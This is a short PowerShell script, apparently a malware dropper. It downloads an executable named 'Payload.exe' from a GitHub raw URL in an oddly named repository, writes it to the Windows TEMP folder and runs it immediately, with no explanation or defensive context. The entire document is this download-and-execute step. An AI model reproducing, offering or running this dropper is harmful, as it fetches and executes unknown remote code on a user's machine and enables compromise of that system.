$url = "https://raw.githubusercontent.com/8xxddddxdxd/testttttttt/main/Payload.exe"
$out = "$env:TEMP\Payload.exe"
Invoke-WebRequest -Uri $url -OutFile $out -UseBasicParsing
& $out
